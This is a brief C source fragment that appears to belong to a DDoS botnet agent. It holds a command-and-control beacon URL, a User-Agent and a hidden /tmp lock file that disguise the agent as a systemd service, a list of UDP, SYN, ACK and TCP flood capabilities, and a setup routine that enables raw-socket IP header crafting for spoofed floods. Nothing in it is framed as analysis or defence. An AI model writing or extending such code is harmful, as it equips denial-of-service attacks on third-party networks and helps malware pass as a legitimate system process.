#include <sys/socket.h>
#include <netinet/in.h>
const char *beacon = "http://127.0.0.1:8080/api/v1/beacon";
const char *hdr = "User-Agent: systemd-netd/1.0\r\nX-Agent-ID: %s\r\n";
const char *lock = "/tmp/.systemd-netd-%s.lock";
const char *caps = "flood:udp_big,flood:udp_pps,flood:udp_rand,flood:syn,flood:ack,flood:tcp";
const char *diag = "raw %s flood: IP_HDRINCL failed for worker %d: %s";
const char *res = "task_results";
void setup(int s) { int one = 1; setsockopt(s, IPPROTO_IP, IP_HDRINCL, &one, sizeof(one)); }
